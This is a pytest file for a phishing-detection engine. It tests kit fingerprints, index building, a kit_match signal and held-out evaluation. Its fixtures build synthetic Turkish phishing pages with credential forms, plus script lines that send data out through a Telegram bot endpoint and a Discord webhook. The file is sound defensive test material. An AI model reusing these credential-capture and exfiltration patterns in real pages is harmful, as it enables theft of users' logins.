"""Issue #7: phishing-kit fingerprints, the kit index and the kit_match signal."""
import json

from app.discovery.analysis import assess, extract
from modules.dataset import evaluate
from modules.dataset import kits as dataset_kits
from modules.dataset.store import Sample, Store
from modules.engine import kits
from modules.engine import score as engine
from modules.engine.page_signals import Page


def kit_page(title='Hesap Doğrulama', bot='123456789'):
    """A typical copied kit: own asset folder, a PHP drop, a Telegram bot, a stable skeleton."""
    body = ''.join(f'<div class="row"><span>{i}</span><p>metin</p></div>' for i in range(12))
    return (f'<html><head><title>{title}</title>'
            '<link rel="stylesheet" href="/assets/kit-x/css/app.css?v=3">'
            '<script src="/assets/kit-x/js/main.js?v=9"></script>'
            '<script src="https://code.jquery.com/jquery-3.7.1.min.js"></script></head><body>'
            f'{body}<form action="next.php" method="post"><input name="tckn"><input type="password" name="sifre">'
            f'<button>Devam</button></form><script>fetch("https://api.telegram.org/bot{bot}:AAH/sendMessage")</script>'
            '</body></html>')


def news_page():
    body = ''.join(f'<article><h2>Haber {i}</h2><p>içerik</p></article>' for i in range(20))
    return ('<html><head><title>Haberler</title><script src="/wp-includes/js/jquery/jquery.min.js"></script>'
            f'<link rel="stylesheet" href="/wp-content/themes/x/style.css"></head><body>{body}'
            '<form action="/ara"><input type="search" name="q"></form></body></html>')


def _s(url, label, html, source='openphish'):
    return Sample(url, label, source, '2026-12-09T00:00:00+00:00', 200, url, html)


# ── fingerprints ─────────────────────────────────────────────────────

def test_the_same_kit_on_different_domains_gives_the_same_tokens():
    a = kits.fingerprint(kit_page(title='Giriş'), 'https://garanti-onay.top/x/')
    b = kits.fingerprint(kit_page(title='Login'), 'https://secure-check.xyz/')
    assert a == b
    assert any(t.startswith('dom:') for t in a) and any(t.startswith('assets:') for t in a)
    assert any(t.startswith('form:') for t in a)
    assert 'exfil:tg:123456789' in a
    assert 'asset:/assets/kit-x/js/main.js' in a


def test_shared_building_blocks_are_never_kit_tokens():
    tokens = kits.fingerprint(news_page(), 'https://news.example/')
    joined = ' '.join(tokens)
    assert 'jquery' not in joined and 'wp-' not in joined
    assert not any(t.startswith(('form:', 'assets:', 'exfil:')) for t in tokens)
    # Third-party files are not the site's own either.
    assert all('code.jquery.com' not in t for t in kits.fingerprint(kit_page(), 'https://a.top/'))


def test_tiny_pages_have_no_skeleton_token():
    assert not any(t.startswith('dom:') for t in kits.fingerprint('<html><body><p>hi</p></body></html>', 'https://a.top/'))
    assert kits.fingerprint('', 'https://a.top/') == []


def test_discord_webhooks_are_exfil_tokens():
    html = '<script>post("https://discord.com/api/webhooks/123456789012345678/abc")</script>'
    assert 'exfil:discord:123456789012345678' in kits.fingerprint(html, 'https://a.top/')


# ── index building ───────────────────────────────────────────────────

def test_a_token_on_three_operators_and_no_legit_page_becomes_a_kit():
    samples = [_s(f'https://op{i}-kit.top/', 1, kit_page(bot=str(100000 + i))) for i in range(3)]
    samples.append(_s('https://news.example/', 0, news_page(), 'tranco'))
    idx = dataset_kits.build(samples)
    assert len(idx.kits) == 1 and idx.kits[0].sites == 3
    assert idx.match(kits.fingerprint(kit_page(bot='999999'), 'https://brand-new.top/')) is not None
    assert idx.match(kits.fingerprint(news_page(), 'https://another-news.example/')) is None


def test_a_token_seen_on_any_legit_page_is_not_a_marker():
    samples = [_s(f'https://op{i}-kit.top/', 1, kit_page(bot=str(100000 + i))) for i in range(3)]
    samples.append(_s('https://real-bank.example/', 0, kit_page(bot='555555'), 'login'))
    assert dataset_kits.build(samples).kits == []


def test_copies_on_one_operator_count_once():
    samples = [_s(f'https://kit-host.top/p{i}', 1, kit_page(bot=str(100000 + i))) for i in range(5)]
    assert dataset_kits.build(samples).kits == []


def test_one_telegram_bot_on_two_sites_is_enough():
    samples = [_s('https://a-kit.top/', 1, '<p>x</p><script>"api.telegram.org/bot777777777:K"</script>'),
               _s('https://b-kit.xyz/', 1, '<div>y</div><script>"api.telegram.org/bot777777777:K"</script>')]
    idx = dataset_kits.build(samples)
    assert [k.tokens for k in idx.kits] == [['exfil:tg:777777777']]


def test_samples_sharing_different_markers_merge_into_one_kit():
    # A and B share a bot, B and C share the kit files: one kit of three sites.
    tg = '<script>"api.telegram.org/bot888888888:K"</script>'
    a = _s('https://a-kit.top/', 1, '<p>a</p>' + tg)
    b = _s('https://b-kit.top/', 1, kit_page(bot='888888888'))
    c = _s('https://c-kit.top/', 1, kit_page(bot='101010'))
    d = _s('https://d-kit.top/', 1, kit_page(bot='202020'))
    idx = dataset_kits.build([a, b, c, d])
    assert len(idx.kits) == 1 and idx.kits[0].sites == 4


def test_coverage_counts_phishing_in_kits_and_never_legit():
    samples = [_s(f'https://op{i}-kit.top/', 1, kit_page(bot=str(100000 + i))) for i in range(3)]
    samples += [_s('https://lone.top/', 1, '<p>other</p>'), _s('https://news.example/', 0, news_page(), 'tranco')]
    cov = dataset_kits.coverage(samples, dataset_kits.build(samples))
    assert cov.as_dict() == {'phishing': 4, 'phishing_in_kit': 3, 'share': 0.75, 'legit': 1, 'legit_in_kit': 0}


# ── engine use ───────────────────────────────────────────────────────

def test_index_round_trips_and_reloads_from_disk(tmp_path):
    idx = kits.KitIndex([kits.Kit('kit-1', 4, ['exfil:tg:1', 'dom:abc'])], '2026-12-09T00:00:00+00:00')
    path = tmp_path / 'kits.json'
    path.write_text(idx.to_json())
    loaded = kits.index(path)
    assert loaded.match(['dom:abc']).sites == 4 and loaded.built_at == idx.built_at
    path.write_text('not json')
    import os
    os.utime(path, (1, 1))
    assert kits.index(path).kits == []
    assert kits.index(tmp_path / 'missing.json').kits == []


def test_kit_match_signal_explains_the_kit_size():
    samples = [_s(f'https://op{i}-kit.top/', 1, kit_page(bot=str(100000 + i))) for i in range(3)]
    with kits.using(dataset_kits.build(samples)):
        sig = kits.kit_signals(kit_page(bot='1'), 'https://fresh-kit.top/')
    assert [s.code for s in sig] == ['kit_match'] and '3 oltalama sitesinde' in sig[0].reason
    assert sig[0].group == 'content'
    # Outside the override the default index (no file in tests) is used again.
    assert kits.kit_signals(kit_page(bot='1'), 'https://fresh-kit.top/') == []


def test_engine_adds_kit_match_for_a_page_built_from_a_known_kit():
    samples = [_s(f'https://op{i}-kit.top/', 1, kit_page(bot=str(100000 + i))) for i in range(3)]
    page = Page('https://fresh-kit.top/', 200, kit_page(bot='31337'))
    with kits.using(dataset_kits.build(samples)):
        _, signals, _, _ = engine.collect_url('https://fresh-kit.top/', fetch=lambda _u: page, rdap=lambda _r: None)
    assert 'kit_match' in {s.code for s in signals}


def test_evaluation_learns_kits_from_the_tuning_half_only(tmp_path, monkeypatch):
    """A kit that only exists among held-out pages must not be 'recognised' by evaluation,
    even when the live index file (built from everything) contains it."""
    store = Store(tmp_path)
    held = [f'https://h{i}-kit.top/' for i in range(40) if evaluate.held_out(f'https://h{i}-kit.top/')][:3]
    for i, url in enumerate(held):
        store.add(_s(url, 1, kit_page(bot=str(400000 + i))))
    store.add(_s('https://news.example/', 0, news_page(), 'tranco'))
    leaked = dataset_kits.build(list(store.load()))
    assert leaked.kits, 'the full-data index does contain the kit'
    monkeypatch.setattr(kits, 'KITS_FILE', tmp_path / 'kits.json')
    kits.KITS_FILE.write_text(leaked.to_json())

    result = evaluate.run(store, record=False)
    assert result['kits']['learned_from'] == 'tune' and result['kits']['kits'] == 0
    assert result['kits']['held_out']['phishing_in_kit'] == 0


def test_build_and_save_writes_the_engine_index(tmp_path, monkeypatch):
    store = Store(tmp_path)
    for i in range(3):
        store.add(_s(f'https://op{i}-kit.top/', 1, kit_page(bot=str(100000 + i))))
    monkeypatch.setattr(kits, 'KITS_FILE', tmp_path / 'engine' / 'kits.json')
    out = dataset_kits.build_and_save(store)
    assert out['kits'] == 1 and out['coverage']['share'] == 1.0
    assert json.loads(kits.KITS_FILE.read_text())['kits'][0]['sites'] == 3


# ── discovery crawler ────────────────────────────────────────────────

def test_discovery_reports_a_known_kit_as_evidence():
    samples = [_s(f'https://op{i}-kit.top/', 1, kit_page(bot=str(100000 + i))) for i in range(3)]
    with kits.using(dataset_kits.build(samples)):
        features = extract(kit_page(bot='4242'), 'https://cert-stream-hit.top/')
    assert features['kit']['sites'] == 3
    evidence = assess(features)['evidence']
    assert 'kit_match' in {e['code'] for e in evidence}
    assert extract(news_page(), 'https://news.example/')['kit'] is None


def test_one_common_file_name_is_not_a_kit():
    from modules.engine.kits import Kit, KitIndex
    files = ['asset:/assets/js/index.js', 'asset:/assets/js/car-card.js', 'asset:/assets/css/contact-fabs.css']
    kit = Kit('kit-x', 12, [*files, 'dom:abc'])
    index = KitIndex([kit])
    assert index.match(files[:1]) is None and index.match(files[:2]) is None
    assert index.match(files) is kit and index.match(['dom:abc']) is kit
